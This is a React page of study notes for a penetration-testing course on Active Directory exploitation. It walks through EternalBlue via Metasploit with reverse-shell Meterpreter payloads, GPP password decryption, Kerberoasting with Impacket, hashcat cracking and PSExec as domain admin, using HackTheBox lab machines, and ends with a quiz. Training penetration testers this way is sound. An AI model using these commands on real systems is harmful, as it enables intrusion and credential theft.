import Callout from "@/components/Callout";
import CodeBlock from "@/components/CodeBlock";
import Quiz from "@/components/Quiz";
import Sidebar from "@/components/Sidebar";
import TopNav from "@/components/TopNav";
import VideoSection from "@/components/VideoSection";

const sidebarLinks = [
  { id: "overview", label: "Week 10 Overview" },
  { id: "housekeeping", label: "Housekeeping" },
  { id: "ms17-010", label: "MS17-010 Background" },
  { id: "blue-scan", label: "Blue Machine Scan" },
  { id: "eternalblue", label: "EternalBlue Exploit" },
  { id: "blue-post", label: "Blue Post-Exploitation" },
  { id: "active-scan", label: "Active Machine Scan" },
  { id: "smb-anon", label: "SMB Anonymous Login" },
  { id: "gpp-passwords", label: "GPP/C Passwords" },
  { id: "kerberos", label: "Kerberos Explained" },
  { id: "kerberoasting", label: "Kerberoasting Attack" },
  { id: "hashcat", label: "Cracking with Hashcat" },
  { id: "psexec-admin", label: "PSExec as Domain Admin" },
  { id: "ama", label: "AMA Highlights" },
  { id: "quiz", label: "Quiz" },
];

const quizQuestions = [
  {
    q: "MS17-010 is related to…",
    options: [
      "SMB vulnerability (EternalBlue)",
      "DNS spoofing",
      "RDP brute force",
    ],
    answer: 0,
  },
  {
    q: "EternalBlue was leaked by…",
    options: [
      "Anonymous",
      "Shadow Brokers (NSA exploit)",
      "Russian hackers",
    ],
    answer: 1,
  },
  {
    q: "When exploiting MS17-010, you should…",
    options: [
      "Run it immediately without asking",
      "Ask the client first — it may crash the system",
      "Only run on weekends",
    ],
    answer: 1,
  },
  {
    q: "On 64-bit Windows, Mimikatz is loaded as…",
    options: [
      "load mimikatz",
      "load kiwi",
      "load password_dump",
    ],
    answer: 1,
  },
  {
    q: "GPP/C passwords are found in…",
    options: [
      "groups.xml file",
      "registry",
      "SAM database",
    ],
    answer: 0,
  },
  {
    q: "To decrypt GPP passwords, use…",
    options: [
      "hashcat",
      "gpp-decrypt (built into Kali)",
      "john the ripper",
    ],
    answer: 1,
  },
  {
    q: "Kerberos uses…",
    options: [
      "Passwords only",
      "Tickets for authentication",
      "SSH keys",
    ],
    answer: 1,
  },
  {
    q: "KDC stands for…",
    options: [
      "Key Distribution Center",
      "Kerberos Domain Controller",
      "Key Decryption Center",
    ],
    answer: 0,
  },
  {
    q: "SPN stands for…",
    options: [
      "Secure Protocol Name",
      "Service Principal Name",
      "System Principal Name",
    ],
    answer: 1,
  },
  {
    q: "To request Kerberos service tickets, use…",
    options: [
      "get_user_spns.py (Impacket)",
      "kerberoast.py",
      "tgs_request.py",
    ],
    answer: 0,
  },
  {
    q: "Hashcat mode for Kerberos TGS tickets is…",
    options: ["5600", "13100", "1000"],
    answer: 1,
  },
  {
    q: "After cracking a Kerberos ticket, you can…",
    options: [
      "Only view the password",
      "Use the password with PSExec/CrackMapExec",
      "Nothing, it's useless",
    ],
    answer: 1,
  },
];

const bullets =
  "list-disc space-y-1.5 pl-5 text-sm leading-relaxed text-slate-300";

export default function PartTen() {
  return (
    <div className="min-h-screen bg-bg">
      <TopNav subtitle="Part 10 · AD Exploitation Part 3" />

      <div className="mx-auto flex max-w-7xl gap-10 px-4 py-10 md:px-8">
        <Sidebar links={sidebarLinks} />

        <main className="min-w-0 flex-1 max-w-3xl">
          {/* ============ OVERVIEW ============ */}
          <section id="overview" className="scroll-mt-24 mb-10">
            <p className="mb-3 inline-block rounded-full border border-accent/30 bg-accent/10 px-3 py-1 text-xs font-semibold text-accent">
              Part 10 · Study Notes
            </p>
            <h1 className="text-3xl md:text-4xl font-extrabold tracking-tight text-white">
              Active Directory <span className="gradient-text">Exploitation Part 3</span>
            </h1>
            <p className="mt-4 max-w-2xl text-slate-300">
              Week 10 covers three critical AD attack vectors: MS17-010
              (EternalBlue), Kerberoasting, and GPP/C passwords. We exploit
              HackTheBox machines Blue and Active to demonstrate these real-world
              techniques.
            </p>
            <Callout variant="ethics" title="Lab environment only">
              All techniques demonstrated on HackTheBox retired machines. Never
              run these attacks on networks you don&apos;t own or have explicit
              permission to test.
            </Callout>
          </section>

          {/* ============ HOUSEKEEPING ============ */}
          <VideoSection id="housekeeping" title="Housekeeping">
            <ul className={bullets}>
              <li>Penultimate week — next week (May 28th) is the final stream.</li>
              <li><strong>No stream Wednesday, May 29th</strong> — instructor out of town.</li>
              <li>Next week: file transfers, maintaining access, pivoting, cleanup, and legal documents/reporting.</li>
              <li>Subscriber feature: Hue lights color commands (red, blue, green, purple, pink, baby blue, police, RGB).</li>
              <li>Tonight&apos;s lesson will take about an hour.</li>
            </ul>
          </VideoSection>

          {/* ============ MS17-010 ============ */}
          <VideoSection id="ms17-010" title="MS17-010 Background">
            <ul className={bullets}>
              <li><strong>MS17-010</strong> = SMB vulnerability related to EternalBlue, Eternal Champion, Eternal Romance.</li>
              <li>Leaked by <strong>Shadow Brokers</strong> (stolen from NSA).</li>
              <li>Used in ransomware like <strong>WannaCry</strong> — self-propagating, encrypts files across network.</li>
              <li>Very common on internal networks — legacy software, lazy patching, machines that can&apos;t be updated.</li>
              <li>Rare externally (would be exploited already), but common internally.</li>
              <li>Affects Windows 7, Server 2008/2012 (certain service packs).</li>
              <li>Check Microsoft Security Bulletin MS17-010 for vulnerable OS versions.</li>
              <li><strong>Confirmation:</strong> if SMB is open, check for MS17-010 with nmap script or Nessus.</li>
            </ul>
          </VideoSection>

          {/* ============ BLUE SCAN ============ */}
          <VideoSection id="blue-scan" title="Blue Machine Scan">
            <ul className={bullets}>
              <li>Machine: <strong>Blue</strong> on HackTheBox (10.10.10.40).</li>
              <li>Scan with nmap:</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`nmap -sC -sV -p- 10.10.10.40`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Look for port 445 (SMB) open.</li>
              <li>Use MS17-010 detection script:</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`nmap -p445 --script smb-vuln-ms17-010 10.10.10.40`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Output shows <code>VULNERABLE</code> to remote code execution.</li>
              <li>Check client rules: if exploit may take down critical system, ask before running.</li>
            </ul>
          </VideoSection>

          {/* ============ ETERNALBLUE ============ */}
          <VideoSection id="eternalblue" title="EternalBlue Exploit">
            <ul className={bullets}>
              <li>Open Metasploit: <code>msfconsole</code>.</li>
              <li>Search for MS17-010:</li>
            </ul>
            <CodeBlock
              label="Metasploit"
              code={`search ms17-010`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Use exploit: <code>use exploit/windows/smb/ms17_010_eternalblue</code>.</li>
              <li>Set options:</li>
            </ul>
            <CodeBlock
              label="Metasploit"
              code={`set RHOSTS 10.10.10.40\nset LHOST [your Kali IP]\nset LPORT 4444`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Default payload is <code>generic/shell_reverse_tcp</code> — basic command shell.</li>
              <li><strong>Better payload:</strong> use <code>windows/x64/meterpreter/reverse_tcp</code> for full Meterpreter.</li>
            </ul>
            <CodeBlock
              label="Metasploit"
              code={`set payload windows/x64/meterpreter/reverse_tcp\nshow options\nexploit`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>May fail on first try — exploit is tricky, may crash machine if multiple people using it.</li>
              <li>Rerun if it fails 2-3 times.</li>
              <li>Success gives Meterpreter session as <code>NT AUTHORITY\\SYSTEM</code>.</li>
            </ul>
          </VideoSection>

          {/* ============ BLUE POST ============ */}
          <VideoSection id="blue-post" title="Blue Post-Exploitation">
            <ul className={bullets}>
              <li>Check architecture: <code>sysinfo</code> — shows x64 Meterpreter on x64 Windows.</li>
              <li>Dump local hashes: <code>hashdump</code> — get administrator and user hashes.</li>
              <li><strong>Pass-the-hash:</strong> use CrackMapExec or PSExec with these hashes to access other machines.</li>
              <li>Explore filesystem: <code>cd C:\\Users</code>, <code>dir</code> — look for sensitive files in user folders.</li>
              <li>Check network connections: <code>netstat -ano</code> — look for established connections, potential pivot points.</li>
              <li>Check routing: <code>route print</code> — dual-homed machines may have access to other networks.</li>
              <li>Load <strong>Incognito</strong> for token impersonation: <code>load incognito</code>, <code>list_tokens -u</code>.</li>
              <li>Load <strong>Kiwi</strong> (Mimikatz for x64): <code>load kiwi</code>.</li>
              <li>Kiwi commands: <code>creds_all</code>, <code>creds_kerberos</code>, <code>golden_ticket_create</code>, <code>wifi_list</code>.</li>
              <li><strong>Key point:</strong> owning the machine is fast — post-exploitation (enumeration, token use, hash reuse) is where you find value.</li>
            </ul>
          </VideoSection>

          {/* ============ ACTIVE SCAN ============ */}
          <VideoSection id="active-scan" title="Active Machine Scan">
            <ul className={bullets}>
              <li>Machine: <strong>Active</strong> on HackTheBox (10.10.10.100).</li>
              <li>Scan reveals: DNS, Kerberos, LDAP, SMB — signs of a <strong>domain controller</strong>.</li>
              <li>Domain: <code>active.htb</code>.</li>
              <li>SMB signing is <strong>enabled and required</strong> (common on domain controllers).</li>
              <li>Prevents NTLM relay — need other attack vectors.</li>
              <li>Port 445 (SMB) is still interesting — always check SMB first.</li>
              <li>Also has HTTP API — worth investigating.</li>
            </ul>
          </VideoSection>

          {/* ============ SMB ANON ============ */}
          <VideoSection id="smb-anon" title="SMB Anonymous Login">
            <ul className={bullets}>
              <li>Use <strong>smbclient</strong> to enumerate shares:</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`smbclient -L 10.10.10.100`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Hit enter for password — <code>anonymous login successful</code> is a finding.</li>
              <li>Shares visible: C$, ADMIN$, Replication, etc.</li>
              <li>Try connecting to juicy shares (C$, ADMIN$): <code>smbclient //10.10.10.100/ADMIN$</code> — <code>access denied</code>.</li>
              <li><strong>Replication share</strong> works: <code>smbclient //10.10.10.100/Replication</code>.</li>
              <li>Navigate: <code>cd active.htb</code>, <code>ls</code> — see Policies, Scripts, DFSR, Private folders.</li>
              <li>Download all files recursively:</li>
            </ul>
            <CodeBlock
              label="smbclient"
              code={`recurse on\nprompt off\nmget *`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Files downloaded: Groups.xml stands out — known GPP (Group Policy Preferences) file.</li>
            </ul>
          </VideoSection>

          {/* ============ GPP PASSWORDS ============ */}
          <VideoSection id="gpp-passwords" title="GPP/C Passwords">
            <ul className={bullets}>
              <li><strong>GPP</strong> = Group Policy Preferences — allowed domain admins to embed credentials in policies.</li>
              <li>Old feature (up until a few years ago) — some domains still have these files even after migration.</li>
              <li>Open <code>Groups.xml</code> — find <code>cpassword</code> field with encrypted password.</li>
              <li>Also shows username: <code>active.htb\\svc_tgs</code> (service ticket granting service account).</li>
              <li>Decrypt with <code>gpp-decrypt</code> (built into Kali):</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`gpp-decrypt [encrypted_password]`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Get cleartext password for svc_tgs account.</li>
              <li>Use credentials with CrackMapExec, SMB client, PSExec to test access.</li>
              <li><strong>Metasploit module:</strong> <code>post/windows/gather/credentials/gpp</code> — run on any session to find GPP passwords.</li>
              <li><strong>Canary account:</strong> some orgs use fake GPP accounts as honeypots — if accessed, they know attacker is on network.</li>
              <li>Still worth checking on every internal assessment — low-hanging fruit.</li>
            </ul>
          </VideoSection>

          {/* ============ KERBEROS ============ */}
          <VideoSection id="kerberos" title="Kerberos Explained">
            <ul className={bullets}>
              <li><strong>Kerberos</strong> = authentication protocol using tickets.</li>
              <li><strong>KDC</strong> = Key Distribution Center (domain controller).</li>
              <li><strong>Client</strong> requests <strong>TGT</strong> (Ticket Granting Ticket) from KDC.</li>
              <li>KDC validates credentials, sends back encrypted secret key (stored on client).</li>
              <li><strong>Service</strong> (SQL, antivirus, etc.) has <strong>SPN</strong> (Service Principal Name).</li>
              <li>Client uses TGT to request <strong>TGS</strong> (Ticket Granting Service) for specific SPN.</li>
              <li>KDC sends session key if credentials/ticket valid.</li>
              <li><strong>Kerberoasting:</strong> with any valid ticket/TGT, you can request TGS for any SPN.</li>
              <li>Service tickets are encrypted with service account password — can be cracked offline.</li>
            </ul>
          </VideoSection>

          {/* ============ KEROBAKING ============ */}
          <VideoSection id="kerberoasting" title="Kerberoasting Attack">
            <ul className={bullets}>
              <li>Tool: <strong>Impacket</strong> (installed in week 1).</li>
              <li>Use <code>GetUserSPNs.py</code> to request service tickets:</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`cd /opt/Impacket/examples\npython get_user_spns.py active.htb/svc_tgs -dc-ip 10.10.10.100 -request`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>When prompted, enter the decrypted GPP password for svc_tgs.</li>
              <li>Output: <code>$krb5tgs$</code> hash for administrator account.</li>
              <li>This is a Kerberos TGS ticket — crack offline to get admin password.</li>
            </ul>
          </VideoSection>

          {/* ============ HASHCAT ============ */}
          <VideoSection id="hashcat" title="Cracking with Hashcat">
            <ul className={bullets}>
              <li>Copy the <code>$krb5tgs$</code> hash to a file (e.g., <code>kerberoast.hash</code>).</li>
              <li>Hashcat mode for Kerberos TGS: <strong>13100</strong>.</li>
            </ul>
            <CodeBlock
              label="Kali"
              code={`hashcat -m 13100 kerberoast.hash /usr/share/wordlists/rockyou.txt`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>GPU cracks quickly — instructor went through 77% of 14 million passwords in seconds.</li>
              <li>Result: cracked password (e.g., <code>TicketMaster1968</code>).</li>
              <li>Now you have domain administrator credentials.</li>
            </ul>
          </VideoSection>

          {/* ============ PSEXEC ADMIN ============ */}
          <VideoSection id="psexec-admin" title="PSExec as Domain Admin">
            <ul className={bullets}>
              <li>Use cracked admin password with PSExec:</li>
            </ul>
            <CodeBlock
              label="Metasploit"
              code={`use exploit/windows/smb/psexec\nset RHOSTS 10.10.10.100\nset SMBDomain active.htb\nset SMBUser administrator\nset SMBPass TicketMaster1968\nset LHOST [your Kali IP]\nset target 2  # Native upload\nexploit`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Success gives Meterpreter session as <code>NT AUTHORITY\\SYSTEM</code> on domain controller.</li>
              <li>Full domain admin access.</li>
              <li>Load Incognito: <code>load incognito</code>, <code>list_tokens -u</code> — look for additional tokens.</li>
              <li>Hash dump: <code>hashdump</code> — dump all domain hashes.</li>
              <li>Pass hashes around network with CrackMapExec.</li>
              <li><strong>Active</strong> is realistic — demonstrates two common internal tactics: Kerberoasting and GPP/C passwords.</li>
            </ul>
          </VideoSection>

          {/* ============ AMA ============ */}
          <VideoSection id="ama" title="AMA Highlights">
            <ul className={bullets}>
              <li><strong>How does ransomware infect if not exposed externally?</strong> Typically through phishing — malicious file downloads, searches network for SMB, exploits as many machines as possible.</li>
              <li><strong>Internal network access</strong> assumed for three weeks — once on network, MS17-010 is one of easiest machines to drop.</li>
              <li><strong>Canary accounts</strong> — some orgs use fake GPP/C passwords as honeypots to detect attackers.</li>
              <li><strong>Kiwi vs Mimikatz</strong> — Mimikatz is 32-bit, Kiwi is 64-bit (newer and better).</li>
              <li><strong>EternalBlue reliability</strong> — may fail first few tries, can crash machine if multiple people exploiting same target.</li>
            </ul>
          </VideoSection>

          {/* ============ QUIZ ============ */}
          <section id="quiz" className="scroll-mt-24">
            <h2 className="mb-6 text-2xl font-bold text-white">
              Week 10 <span className="gradient-text">Quiz</span>
            </h2>
            <Quiz questions={quizQuestions} />
          </section>
        </main>
      </div>
    </div>
  );
}
